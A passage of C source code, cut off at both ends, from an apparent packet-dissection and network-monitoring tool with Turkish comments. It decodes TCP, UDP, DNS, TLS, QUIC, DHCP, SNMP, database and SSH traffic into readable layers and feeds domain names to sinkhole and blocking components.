    unsigned int seq = ((unsigned int)data[4] << 24) | ((unsigned int)data[5] << 16) |
                       ((unsigned int)data[6] << 8) | (unsigned int)data[7];
    unsigned int ack = ((unsigned int)data[8] << 24) | ((unsigned int)data[9] << 16) |
                       ((unsigned int)data[10] << 8) | (unsigned int)data[11];
    int off_flags = (data[12] << 8) | data[13];
    int hdr_len = ((off_flags >> 12) & 0xF) * 4;
    if (hdr_len < 20 || hdr_len > len) return;
    int flags = off_flags & 0x3F;
    int window = (data[14] << 8) | data[15];
    int avail_payload = len - hdr_len;
    int payload_len = ip_payload_len - hdr_len;
    if (payload_len < 0) payload_len = 0;
    if (payload_len > avail_payload) payload_len = avail_payload;

    /* Arbiter / RST enjeksiyonu icin ham TCP alanlarini sakla */
    pkt->tcp_seq   = seq;
    pkt->tcp_ack   = ack;
    pkt->tcp_flags = (unsigned char)flags;

    snprintf(pkt->src_port, sizeof(pkt->src_port), "%d", sport);
    snprintf(pkt->dst_port, sizeof(pkt->dst_port), "%d", dport);

    /* Flags string */
    char fbuf[32] = {0};
    if (flags & 0x02) strncat(fbuf, "SYN ", sizeof(fbuf) - strlen(fbuf) - 1);
    if (flags & 0x10) strncat(fbuf, "ACK ", sizeof(fbuf) - strlen(fbuf) - 1);
    if (flags & 0x01) strncat(fbuf, "FIN ", sizeof(fbuf) - strlen(fbuf) - 1);
    if (flags & 0x04) strncat(fbuf, "RST ", sizeof(fbuf) - strlen(fbuf) - 1);
    if (flags & 0x08) strncat(fbuf, "PSH ", sizeof(fbuf) - strlen(fbuf) - 1);
    if (flags & 0x20) strncat(fbuf, "URG ", sizeof(fbuf) - strlen(fbuf) - 1);

    strncpy(pkt->protocol, "TCP", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%d → %d [%s] Seq=%u Ack=%u Win=%d Len=%d",
             sport, dport, fbuf, seq, ack, window, payload_len);
    strncpy(pkt->flags, fbuf, sizeof(pkt->flags) - 1);

    add_layer(pkt, LAYER_TCP, "Transmission Control Protocol", pkt->info, base_off, hdr_len,
              "Source Port: %d (%s)\nDestination Port: %d (%s)\n"
              "Sequence Number: %u\nAcknowledgment Number: %u\n"
              "Header Length: %d bytes\nFlags: 0x%02x (%s)\nWindow: %d",
              sport, svc_name(sport), dport, svc_name(dport),
              seq, ack, hdr_len, flags, fbuf, window);

    SEEN(tcp);

    /* Application layer dissection */
    int app_off = base_off + hdr_len;
    const u_char *app = data + hdr_len;
    if (payload_len > 0) {
        if (sport == 80 || dport == 80 || sport == 8080 || dport == 8080 || sport == 8000 || dport == 8000)
            dissect_http(pkt, app, payload_len, app_off);
        else if (sport == 443 || dport == 443 || sport == 8443 || dport == 8443 ||
                 sport == 8883 || dport == 8883)
            dissect_tls(pkt, app, payload_len, app_off);
        else if (sport == 22 || dport == 22)
            dissect_ssh(pkt, app, payload_len, app_off);
        else if (sport == 445 || dport == 445)
            dissect_smb2(pkt, app, payload_len, app_off);
        else if (sport == 88 || dport == 88)
            dissect_kerberos(pkt, app, payload_len, app_off);
        else if (sport == 1883 || dport == 1883)
            dissect_mqtt(pkt, app, payload_len, app_off);
        else if (sport == 502 || dport == 502)
            dissect_modbus(pkt, app, payload_len, app_off);
        else if (sport == 21 || dport == 21)
            dissect_ftp(pkt, app, payload_len, app_off);
        else if (sport == 25 || dport == 25 || sport == 587 || dport == 587)
            dissect_smtp(pkt, app, payload_len, app_off);
        else if (sport == 110 || dport == 110)
            dissect_pop3(pkt, app, payload_len, app_off);
        else if (sport == 143 || dport == 143)
            dissect_imap(pkt, app, payload_len, app_off);
        else if (sport == 53 || dport == 53)
            dissect_dns_tcp(pkt, app, payload_len, app_off);
        else if (sport == 3306 || dport == 3306)
            dissect_mysql(pkt, app, payload_len, app_off);
        else if (sport == 5432 || dport == 5432)
            dissect_postgres(pkt, app, payload_len, app_off);
        else if (sport == 6379 || dport == 6379)
            dissect_redis(pkt, app, payload_len, app_off);
        else if (sport == 27017 || dport == 27017)
            dissect_mongodb(pkt, app, payload_len, app_off);
        else if (sport == 3389 || dport == 3389)
            dissect_rdp(pkt, app, payload_len, app_off);
        else if (sport == 5900 || dport == 5900 || sport == 5901 || dport == 5901)
            dissect_vnc(pkt, app, payload_len, app_off);
        else if (payload_len < 256)
            dissect_raw_text(pkt, app, payload_len, app_off, sport, dport);
    }
}

/* ---------- UDP ---------- */
static void dissect_udp(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 8) return;
    int sport = (data[0] << 8) | data[1];
    int dport = (data[2] << 8) | data[3];
    int ulen = (data[4] << 8) | data[5];

    snprintf(pkt->src_port, sizeof(pkt->src_port), "%d", sport);
    snprintf(pkt->dst_port, sizeof(pkt->dst_port), "%d", dport);

    strncpy(pkt->protocol, "UDP", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%d → %d Len=%d", sport, dport, ulen);

    add_layer(pkt, LAYER_UDP, "User Datagram Protocol", pkt->info, base_off, 8,
              "Source Port: %d (%s)\nDestination Port: %d (%s)\nLength: %d",
              sport, svc_name(sport), dport, svc_name(dport), ulen);

    SEEN(udp);

    /* Application layer */
    int avail_payload = len - 8;
    int payload_len = ulen - 8;
    if (payload_len < 0) payload_len = 0;
    if (payload_len > avail_payload) payload_len = avail_payload;
    int app_off = base_off + 8;
    const u_char *app = data + 8;

    if (payload_len > 0) {
        if (sport == 53 || dport == 53)
            dissect_dns(pkt, app, payload_len, app_off);
        else if (sport == 88 || dport == 88)
            dissect_kerberos(pkt, app, payload_len, app_off);
        else if (sport == 443 || dport == 443)
            dissect_quic(pkt, app, payload_len, app_off);
        else if (sport == 67 || dport == 67 || sport == 68 || dport == 68)
            dissect_dhcp(pkt, app, payload_len, app_off);
        else if (sport == 137 || dport == 137 || sport == 138 || dport == 138)
            dissect_netbios(pkt, app, payload_len, app_off);
        else if (sport == 5353 || dport == 5353)
            dissect_mdns(pkt, app, payload_len, app_off);
        else if (sport == 5355 || dport == 5355)
            dissect_llmnr(pkt, app, payload_len, app_off);
        else if (sport == 1900 || dport == 1900)
            dissect_ssdp(pkt, app, payload_len, app_off);
        else if (sport == 123 || dport == 123)
            dissect_ntp(pkt, app, payload_len, app_off);
        else if (sport == 161 || dport == 161 || sport == 162 || dport == 162)
            dissect_snmp(pkt, app, payload_len, app_off);
        else if (sport == 514 || dport == 514)
            dissect_syslog(pkt, app, payload_len, app_off);
        else if (sport == 69 || dport == 69)
            dissect_tftp(pkt, app, payload_len, app_off);
        else if (sport == 3478 || dport == 3478 || sport == 3479 || dport == 3479)
            dissect_stun(pkt, app, payload_len, app_off);
        else if (payload_len < 256)
            dissect_raw_text(pkt, app, payload_len, app_off, sport, dport);
    }
}

/* ---------- DNS ---------- */
static void dissect_dns(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 12) return;
    int tx_id = (data[0] << 8) | data[1];
    int flags = (data[2] << 8) | data[3];
    int qdcount = (data[4] << 8) | data[5];
    int ancount = (data[6] << 8) | data[7];
    int nscount = (data[8] << 8) | data[9];
    int arcount = (data[10] << 8) | data[11];
    int is_resp = (flags & 0x8000) ? 1 : 0;
    int opcode = (flags >> 11) & 0xF;
    int rcode = flags & 0xF;

    /* İlk sorgu adını çözmeye çalış (hem Query hem Response için) */
    char qname[256] = "?";
    int qname_off = -1;
    if (qdcount > 0 && len > 12) {
        qname_off = parse_dns_name(qname, sizeof(qname), data, 12, len);
    }

    /* Arbiter: yapısal alan adı + sinkhole için ham DNS mesajı */
    char dom[MAX_DOMAIN_LEN] = "";
    if (qdcount > 0 && qname[0] && strcmp(qname, "?") != 0) {
        snprintf(dom, sizeof(dom), "%s", qname);
        domain_normalize(dom);
    }
    if (!is_resp && dom[0]) {
        strncpy(pkt->app_domain, dom, MAX_DOMAIN_LEN - 1);
        pkt->app_domain[MAX_DOMAIN_LEN - 1] = '\0';
        pkt->domain_kind = DOMAIN_KIND_DNS;
    }
    if (!is_resp && qname_off > 0) {
        int msg_len = qname_off + 4;   /* qname sonu + qtype + qclass */
        if (msg_len > DNS_MSG_MAX) msg_len = DNS_MSG_MAX;
        if (msg_len > len) msg_len = len;
        if (msg_len > 12) {
            memcpy(pkt->dns_msg, data, msg_len);
            pkt->dns_msg_len = msg_len;
        }
    }

    /* Pasif DNS Response A-kaydi ogrenimi -> ATLAS IP<->Domain tablosu */
    if (is_resp && ancount > 0 && qname_off > 0 && dom[0]) {
        int off = qname_off + 4;
        for (int q = 1; q < qdcount && off < len; q++) {
            char skip_q[64];
            off = parse_dns_name(skip_q, sizeof(skip_q), data, off, len) + 4;
        }
        int max_ans = ancount < 16 ? ancount : 16;
        for (int a = 0; a < max_ans && off + 10 < len; a++) {
            char rr_name[64];
            off = parse_dns_name(rr_name, sizeof(rr_name), data, off, len);
            if (off + 10 > len) break;
            int rtype  = (data[off] << 8) | data[off + 1];
            int rclass = (data[off + 2] << 8) | data[off + 3];
            int rdlen  = (data[off + 8] << 8) | data[off + 9];
            off += 10;
            if (off + rdlen > len) break;
            if (rtype == 1 && rclass == 1 && rdlen == 4) {
                char ip4[32];
                snprintf(ip4, sizeof(ip4), "%u.%u.%u.%u",
                         data[off], data[off + 1], data[off + 2], data[off + 3]);
                if (!g_siphon_sandbox_dissect) atlas_note_dns_answer(dom, ip4);
            }
            off += rdlen;
        }
    }

    strncpy(pkt->protocol, "DNS", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%s TX=0x%04x %s Q=%d R=%d",
             is_resp ? "Response" : "Query", tx_id, qname, qdcount, ancount);

    add_layer(pkt, LAYER_DNS, "Domain Name System", pkt->info, base_off, len,
              "Transaction ID: 0x%04x\nFlags: 0x%04x\nOpcode: %d\nResponse: %s\n"
              "Questions: %d\nAnswers: %d\nAuthority: %d\nAdditional: %d\nReturn Code: %d",
              tx_id, flags, opcode, is_resp ? "Yes" : "No",
              qdcount, ancount, nscount, arcount, rcode);

    SEEN(dns);
}

/* ---------- DNS TCP ---------- */
static void dissect_dns_tcp(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 2) return;
    // int dns_len = (data[0] << 8) | data[1];
    if (len - 2 > 0) dissect_dns(pkt, data + 2, len - 2, base_off + 2);
}

/* ---------- HTTP/HTTPS ---------- */
static void dissect_http(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 4) return;

    /* Metot kontrolü */
    int is_http = 0;
    const char *methods[] = {"GET ", "POST", "PUT ", "PATC", "HEAD", "DELE", "OPTI", "CONN", "HTTP"};
    for (int i = 0; i < 9; i++) {
        if (len >= 4 && memcmp(data, methods[i], 4) == 0) { is_http = 1; break; }
    }
    if (!is_http) return;

    /* İlk satırı al */
    char line[512];
    int copy_len = (len < (int)sizeof(line) - 1) ? len : (int)sizeof(line) - 1;
    memcpy(line, data, copy_len);
    line[copy_len] = '\0';
    char *cr = strpbrk(line, "\r\n");
    if (cr) *cr = '\0';

    strncpy(pkt->protocol, "HTTP", sizeof(pkt->protocol) - 1);
    strncpy(pkt->info, line, sizeof(pkt->info) - 1);

    /* Arbiter: Host başlığından yapısal alan adı */
    {
        char host[MAX_DOMAIN_LEN];
        if (find_http_host(data, len, host, sizeof(host)) && host[0]) {
            strncpy(pkt->app_domain, host, MAX_DOMAIN_LEN - 1);
            pkt->app_domain[MAX_DOMAIN_LEN - 1] = '\0';
            pkt->domain_kind = DOMAIN_KIND_HTTP;
            char tmp[512];
            snprintf(tmp, sizeof(tmp), "%.300s [Host: %.120s]", pkt->info, host);
            strncpy(pkt->info, tmp, sizeof(pkt->info) - 1);
        }
    }

    add_layer(pkt, LAYER_HTTP, "Hypertext Transfer Protocol", line, base_off, len,
              "%s", line);
    SEEN(http);
}

/* ---------- TLS ---------- */
static void dissect_tls(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 5) return;
    if (data[0] < 20 || data[0] > 23 || data[1] != 3) return;

    int ct = data[0];
    int version = (data[1] << 8) | data[2];
    int tls_len = (data[3] << 8) | data[4];

    const char *ct_str = (ct == 20) ? "Change Cipher Spec" :
                         (ct == 21) ? "Alert" :
                         (ct == 22) ? "Handshake" :
                         (ct == 23) ? "Application Data" : "Unknown";

    char vstr[16];
    if (version == 0x0301) snprintf(vstr, sizeof(vstr), "TLSv1.0");
    else if (version == 0x0302) snprintf(vstr, sizeof(vstr), "TLSv1.1");
    else if (version == 0x0303) snprintf(vstr, sizeof(vstr), "TLSv1.2");
    else if (version == 0x0304) snprintf(vstr, sizeof(vstr), "TLSv1.3");
    else snprintf(vstr, sizeof(vstr), "0x%04x", version);

    strncpy(pkt->protocol, "TLS", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%s %s Len=%d", vstr, ct_str, tls_len);

    add_layer(pkt, LAYER_TLS, "Transport Layer Security", pkt->info, base_off, len,
              "Content Type: %d (%s)\nVersion: %s\nLength: %d", ct, ct_str, vstr, tls_len);
    SEEN(tls);

    /* Client Hello icindeki SNI -> yapısal alan adı (Arbiter) */
    if (ct == 22 && len > 5 && data[5] == 1) {
        char sni[MAX_DOMAIN_LEN];
        if (tls_extract_sni(data, len, sni, sizeof(sni)) && sni[0]) {
            strncpy(pkt->app_domain, sni, MAX_DOMAIN_LEN - 1);
            pkt->app_domain[MAX_DOMAIN_LEN - 1] = '\0';
            pkt->domain_kind = DOMAIN_KIND_SNI;
            char tmp[512];
            snprintf(tmp, sizeof(tmp), "%.300s [SNI: %.120s]", pkt->info, sni);
            strncpy(pkt->info, tmp, sizeof(pkt->info) - 1);
        }
    }
}

/* ---------- QUIC ---------- */
static void dissect_quic(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    strncpy(pkt->protocol, "QUIC", sizeof(pkt->protocol) - 1);

    char sni[MAX_DOMAIN_LEN] = {0};
    char ja4[48] = {0};
    int got = quic_initial_inspect(data, len, sni, (int)sizeof(sni), ja4, (int)sizeof(ja4));
    if (got && (sni[0] || ja4[0])) {
        if (sni[0]) {
            strncpy(pkt->app_domain, sni, MAX_DOMAIN_LEN - 1);
            pkt->app_domain[MAX_DOMAIN_LEN - 1] = '\0';
        }
        if (ja4[0]) {
            snprintf(pkt->quic_ja4, sizeof(pkt->quic_ja4), "%s", ja4);
        }
        pkt->domain_kind = DOMAIN_KIND_QUIC;
        snprintf(pkt->info, sizeof(pkt->info), "QUIC Initial%s%.120s%s%s%s",
                 sni[0] ? " [SNI: " : "", sni, sni[0] ? "]" : "",
                 ja4[0] ? " JA4=" : "", ja4);
        add_layer(pkt, LAYER_UDP, "QUIC (Initial)", pkt->info, base_off, len,
                  "SNI: %s\nJA4: %s", sni[0] ? sni : "-", ja4[0] ? ja4 : "-");
    } else {
        snprintf(pkt->info, sizeof(pkt->info), "QUIC Initial (SNI unavailable)");
        add_layer(pkt, LAYER_UDP, "QUIC (Initial)", pkt->info, base_off, len,
                  "SNI not available (fragmented or undecryptable)");
    }
}

/* ---------- DHCP ---------- */
static void dissect_dhcp(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 240) return;
    int op = data[0];
    int dhcp_type = 0;
    char server_ip[16] = "?", client_ip[16], yiaddr[16];

    snprintf(client_ip, sizeof(client_ip), "%d.%d.%d.%d", data[12], data[13], data[14], data[15]);
    snprintf(yiaddr, sizeof(yiaddr), "%d.%d.%d.%d", data[16], data[17], data[18], data[19]);

    /* DHCP option 53 (message type) */
    for (int i = 240; i < len - 2; ) {
        if (data[i] == 255) break;
        if (data[i] == 0) { i++; continue; }
        if (data[i] == 53 && i + 2 < len) {
            dhcp_type = data[i + 2];
            break;
        }
        i += data[i + 1] + 2;
    }

    const char *type_str = "";
    switch (dhcp_type) {
        case 1: type_str = "DISCOVER"; break;
        case 2: type_str = "OFFER"; break;
        case 3: type_str = "REQUEST"; break;
        case 4: type_str = "DECLINE"; break;
        case 5: type_str = "ACK"; break;
        case 6: type_str = "NAK"; break;
        case 7: type_str = "RELEASE"; break;
        case 8: type_str = "INFORM"; break;
    }

    strncpy(pkt->protocol, "DHCP", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%s %s → %s", type_str, client_ip, yiaddr);

    add_layer(pkt, LAYER_DHCP, "Dynamic Host Configuration Protocol", pkt->info, base_off, len,
              "Op: %s (%d)\nClient IP: %s\nYour IP: %s\nServer IP: %s\nMessage Type: %s (%d)",
              op == 1 ? "Request" : "Reply", op, client_ip, yiaddr, server_ip, type_str, dhcp_type);

    SEEN(dhcp);
}

/* ---------- mDNS ---------- */
static void dissect_mdns(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 12) return;
    // int tx_id = (data[0] << 8) | data[1];  // 0 for mDNS
    int flags = (data[2] << 8) | data[3];
    int is_resp = (flags & 0x8000) ? 1 : 0;
    int ancount = (data[6] << 8) | data[7];

    char qname[256] = "?";
    parse_dns_name(qname, sizeof(qname), data, 12, len);

    strncpy(pkt->protocol, "mDNS", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%s %s answers=%d",
             is_resp ? "Response" : "Query", qname, ancount);
    add_layer(pkt, LAYER_MDNS, "Multicast DNS", pkt->info, base_off, len,
              "Name: %s\nResponse: %d\nAnswers: %d", qname, is_resp, ancount);
    SEEN(mdns);
}

/* ---------- LLMNR ---------- */
static void dissect_llmnr(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 12) return;
    int flags = (data[2] << 8) | data[3];
    int is_resp = (flags & 0x8000) ? 1 : 0;
    int ancount = (data[6] << 8) | data[7];
    char qname[256] = "?";
    parse_dns_name(qname, sizeof(qname), data, 12, len);

    strncpy(pkt->protocol, "LLMNR", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%s %s answers=%d",
             is_resp ? "Response" : "Query", qname, ancount);
    add_layer(pkt, LAYER_LLMNR, "Link-Local Multicast Name Resolution", pkt->info, base_off, len,
              "Name: %s\nResponse: %d\nAnswers: %d", qname, is_resp, ancount);
}

/* ---------- NetBIOS ---------- */
static void dissect_netbios(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 4) return;
    int type = data[0];
    int opcode = (data[1] >> 3) & 0x0F;

    const char *type_str = (type == 0) ? "Query" :
                           (type == 0x20) ? "Session" : "Other";

    /* NBNS (UDP/137) soru adi: 32 bayt half-ASCII (A-P) -> 15 karakter */
    char nbname[20] = "";
    if (len >= 12 + 34 && data[12] == 32) {
        int j = 0;
        for (int i = 0; i < 32 && j < 15; i += 2) {
            int hi = data[13 + i] - 'A';
            int lo = data[14 + i] - 'A';
            if (hi < 0 || hi > 15 || lo < 0 || lo > 15) { j = 0; break; }
            char c = (char)((hi << 4) | lo);
            if (c == ' ' || c == '\0') break;
            nbname[j++] = c;
        }
        nbname[j] = '\0';
    }

    strncpy(pkt->protocol, "NetBIOS", sizeof(pkt->protocol) - 1);
    if (nbname[0])
        snprintf(pkt->info, sizeof(pkt->info), "%s name=%s op=%d", type_str, nbname, opcode);
    else
        snprintf(pkt->info, sizeof(pkt->info), "%s op=%d", type_str, opcode);
    add_layer(pkt, LAYER_NETBIOS, "NetBIOS", pkt->info, base_off, len,
              "Type: %d (%s)\nOpcode: %d\nName: %s", type, type_str, opcode,
              nbname[0] ? nbname : "-");
}

/* ---------- SSDP ---------- */
static void dissect_ssdp(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    char line[256];
    int copy_len = (len < 255) ? len : 255;
    memcpy(line, data, copy_len);
    line[copy_len] = '\0';
    char *cr = strpbrk(line, "\r\n");
    if (cr) *cr = '\0';

    strncpy(pkt->protocol, "SSDP", sizeof(pkt->protocol) - 1);
    strncpy(pkt->info, line, sizeof(pkt->info) - 1);
    add_layer(pkt, LAYER_SSDP, "Simple Service Discovery Protocol", line, base_off, len, "%s", line);
}

/* ---------- NTP ---------- */
static void dissect_ntp(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 4) return;
    int mode = data[0] & 0x07;
    int version = (data[0] >> 3) & 0x07;
    int stratum = data[1];

    const char *mode_str = (mode == 3) ? "Client" : (mode == 4) ? "Server" : "Other";

    strncpy(pkt->protocol, "NTP", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "v%d %s stratum=%d", version, mode_str, stratum);
    add_layer(pkt, LAYER_NTP, "Network Time Protocol", pkt->info, base_off, len,
              "Version: %d\nMode: %d (%s)\nStratum: %d", version, mode, mode_str, stratum);
}

/* ---------- SNMP ---------- */
static void dissect_snmp(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 6) return;
    int ver = -1;
    char community[64] = "";
    int pdu = -1;
    if (data[0] == 0x30) {
        int p = 1;
        int l = data[p++];
        if (l & 0x80) {
            int nb = l & 0x7F;
            if (nb < 1 || nb > 4 || p + nb > len) nb = 0;
            p += nb;
        }
        if (p + 2 <= len && data[p] == 0x02) {
            int vl = data[p + 1];
            if (vl > 0 && vl <= 4 && p + 2 + vl <= len) {
                uint32_t uver = 0;
                for (int i = 0; i < vl; i++) uver = (uver << 8) | (uint32_t)data[p + 2 + i];
                ver = (int)uver;
                p += 2 + vl;
            }
        }
        if (p + 2 <= len && data[p] == 0x04) {
            int cl = data[p + 1];
            if (cl > 0 && p + 2 + cl <= len) {
                int take = cl < 63 ? cl : 63;
                memcpy(community, data + p + 2, (size_t)take);
                community[take] = '\0';
                p += 2 + cl;
            }
        }
        if (p < len) pdu = data[p];
    }
    const char *ver_s = (ver == 0) ? "v1" : (ver == 1) ? "v2c" : (ver == 3) ? "v3" : "?";
    const char *pdu_s = (pdu == 0xA0) ? "GetRequest" :
                        (pdu == 0xA1) ? "GetNextRequest" :
                        (pdu == 0xA2) ? "GetResponse" :
                        (pdu == 0xA3) ? "SetRequest" :
                        (pdu == 0xA4) ? "Trap" :
                        (pdu == 0xA5) ? "GetBulk" :
                        (pdu == 0xA6) ? "InformRequest" :
                        (pdu == 0xA7) ? "TrapV2" :
                        (pdu == 0xA8) ? "Report" : "?";
    strncpy(pkt->protocol, "SNMP", sizeof(pkt->protocol) - 1);
    if (community[0])
        snprintf(pkt->info, sizeof(pkt->info), "SNMP%s %s community=%s", ver_s, pdu_s, community);
    else
        snprintf(pkt->info, sizeof(pkt->info), "SNMP%s %s Len=%d", ver_s, pdu_s, len);
    add_layer(pkt, LAYER_SNMP, "Simple Network Management Protocol", pkt->info, base_off, len,
              "Version: %s\nCommunity: %s\nPDU: %s", ver_s,
              community[0] ? community : "-", pdu_s);
}

/* ---------- SYSLOG ---------- */
static void dissect_syslog(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    char line[256];
    int copy_len = (len < 255) ? len : 255;
    memcpy(line, data, copy_len);
    line[copy_len] = '\0';
    char *cr = strpbrk(line, "\r\n");
    if (cr) *cr = '\0';

    strncpy(pkt->protocol, "SYSLOG", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%s", line);
    add_layer(pkt, LAYER_SYSLOG, "Syslog", pkt->info, base_off, len, "%s", line);
}

/* ---------- TFTP ---------- */
static void dissect_tftp(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 2) return;
    int op = (data[0] << 8) | data[1];
    const char *op_str = (op == 1) ? "Read Request" : (op == 2) ? "Write Request" :
                         (op == 3) ? "Data" : (op == 4) ? "Ack" : "Unknown";
    strncpy(pkt->protocol, "TFTP", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%s", op_str);
    add_layer(pkt, LAYER_TFTP, "Trivial File Transfer Protocol", pkt->info, base_off, len,
              "Opcode: %d (%s)", op, op_str);
}

/* ---------- MySQL ---------- */
static void dissect_mysql(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 4) return;
    int pkt_len = data[0] | (data[1] << 8) | (data[2] << 16);
    int seq = data[3];
    int cmd = (len > 4) ? data[4] : -1;

    const char *cmd_str = "";
    switch (cmd) {
        case 0: cmd_str = "Sleep"; break;
        case 1: cmd_str = "Quit"; break;
        case 2: cmd_str = "Init DB"; break;
        case 3: cmd_str = "Query"; break;
        case 14: cmd_str = "Ping"; break;
        case 22: cmd_str = "Prepare"; break;
        default: cmd_str = "Other"; break;
    }

    strncpy(pkt->protocol, "MySQL", sizeof(pkt->protocol) - 1);
    if (cmd == 3 && len > 5) {
        char q[256];
        int qlen = (len - 5 < 255) ? len - 5 : 255;
        memcpy(q, data + 5, qlen);
        q[qlen] = '\0';
        snprintf(pkt->info, sizeof(pkt->info), "Query: %s", q);
    } else {
        snprintf(pkt->info, sizeof(pkt->info), "Seq=%d %s", seq, cmd_str);
    }
    add_layer(pkt, LAYER_MYSQL, "MySQL Protocol", pkt->info, base_off, len,
              "Packet Length: %d\nSequence: %d\nCommand: %d (%s)", pkt_len, seq, cmd, cmd_str);
}

/* ---------- PostgreSQL ---------- */
static void dissect_postgres(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 5) return;
    char tag = data[0];
    uint32_t pkt_len = ((uint32_t)data[1] << 24) | ((uint32_t)data[2] << 16) |
                       ((uint32_t)data[3] << 8)  |  (uint32_t)data[4];

    const char *tag_str = "";
    switch (tag) {
        case 'Q': tag_str = "Query"; break;
        case 'P': tag_str = "Parse"; break;
        case 'B': tag_str = "Bind"; break;
        case 'E': tag_str = "Execute"; break;
        case 'C': tag_str = "Close"; break;
        case 'R': tag_str = "ReadyForQuery"; break;
        default: tag_str = "Other"; break;
    }

    strncpy(pkt->protocol, "PostgreSQL", sizeof(pkt->protocol) - 1);
    if (tag == 'Q' && len > 5) {
        char q[256];
        int qlen = (len - 5 < 255) ? len - 5 : 255;
        memcpy(q, data + 5, qlen);
        q[qlen] = '\0';
        snprintf(pkt->info, sizeof(pkt->info), "Query: %s", q);
    } else {
        snprintf(pkt->info, sizeof(pkt->info), "%s Len=%u", tag_str, pkt_len);
    }
    add_layer(pkt, LAYER_POSTGRES, "PostgreSQL Protocol", pkt->info, base_off, len,
              "Tag: %c (%s)\nLength: %u", tag, tag_str, pkt_len);
}

/* ---------- Redis ---------- */
static void dissect_redis(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    char line[256];
    int copy_len = (len < 255) ? len : 255;
    memcpy(line, data, copy_len);
    line[copy_len] = '\0';
    char *cr = strpbrk(line, "\r\n");
    if (cr) *cr = '\0';

    strncpy(pkt->protocol, "Redis", sizeof(pkt->protocol) - 1);
    strncpy(pkt->info, line, sizeof(pkt->info) - 1);
    add_layer(pkt, LAYER_REDIS, "Redis Protocol", pkt->info, base_off, len, "%s", line);
}

/* ---------- MongoDB ---------- */
static void dissect_mongodb(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 16) return;
    int msg_len = (int)((uint32_t)data[0] | ((uint32_t)data[1] << 8) |
                        ((uint32_t)data[2] << 16) | ((uint32_t)data[3] << 24));
    int req_id = (data[4] | (data[5] << 8));
    int op = (int)((uint32_t)data[12] | ((uint32_t)data[13] << 8) |
                   ((uint32_t)data[14] << 16) | ((uint32_t)data[15] << 24));

    const char *op_str = "";
    switch (op) {
        case 2004: op_str = "OP_QUERY"; break;
        case 2010: op_str = "OP_INSERT"; break;
        case 2001: op_str = "OP_UPDATE"; break;
        case 2007: op_str = "OP_DELETE"; break;
        case 2005: op_str = "OP_GET_MORE"; break;
        default: op_str = "Unknown"; break;
    }

    strncpy(pkt->protocol, "MongoDB", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%s ID=%d", op_str, req_id);
    add_layer(pkt, LAYER_MONGODB, "MongoDB Wire Protocol", pkt->info, base_off, len,
              "Message Length: %d\nRequest ID: %d\nOpcode: %d (%s)", msg_len, req_id, op, op_str);
}

/* ---------- SSH ---------- */
static void dissect_ssh(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    char line[256];
    int copy_len = (len < 255) ? len : 255;
    memcpy(line, data, copy_len);
    line[copy_len] = '\0';
    char *cr = strpbrk(line, "\r\n");
    if (cr) *cr = '\0';

    strncpy(pkt->protocol, "SSH", sizeof(pkt->protocol) - 1);
    if (strstr(line, "SSH-")) {
        snprintf(pkt->info, sizeof(pkt->info), "%s", line);
        add_layer(pkt, LAYER_SSH, "Secure Shell", pkt->info, base_off, len, "Banner: %s", line);
        return;
    }
    /* Binary SSH paketi: packet_length(4) padding_length(1) msg_type(1) */
    if (len >= 22 && data[5] == 20) {   /* SSH_MSG_KEXINIT */
        int p = 22;   /* msg_type(1) + 16 bayt cookie */
        char kex[64] = "", hkey[64] = "", enc[64] = "";
        for (int list = 0; list < 3; list++) {
            if (p + 4 > len) break;
            uint32_t ll = ((uint32_t)data[p] << 24) | ((uint32_t)data[p + 1] << 16) |
                          ((uint32_t)data[p + 2] << 8) | (uint32_t)data[p + 3];
            p += 4;
            if (ll > (uint32_t)(len - p)) break;
            int take = ll < 63u ? (int)ll : 63;
            char tmp[64];
            memcpy(tmp, data + p, (size_t)take);
            tmp[take] = '\0';
            char *comma = strchr(tmp, ',');
            if (comma) *comma = '\0';
            if (list == 0) snprintf(kex, sizeof(kex), "%s", tmp);
            else if (list == 1) snprintf(hkey, sizeof(hkey), "%s", tmp);
            else snprintf(enc, sizeof(enc), "%s", tmp);
            p += (int)ll;
        }
        snprintf(pkt->info, sizeof(pkt->info), "KEXINIT kex=%s hostkey=%s enc=%s",
                 kex, hkey, enc);
        add_layer(pkt, LAYER_SSH, "Secure Shell", pkt->info, base_off, len,
                  "Message: SSH_MSG_KEXINIT (20)\nKEX: %s\nHost Key: %s\nCipher: %s",
                  kex, hkey, enc);
        return;
    }
    if (len >= 6) {
        int mtype = data[5];
        const char *mn = (mtype == 21) ? "NEWKEYS" : (mtype == 1) ? "DISCONNECT" : NULL;
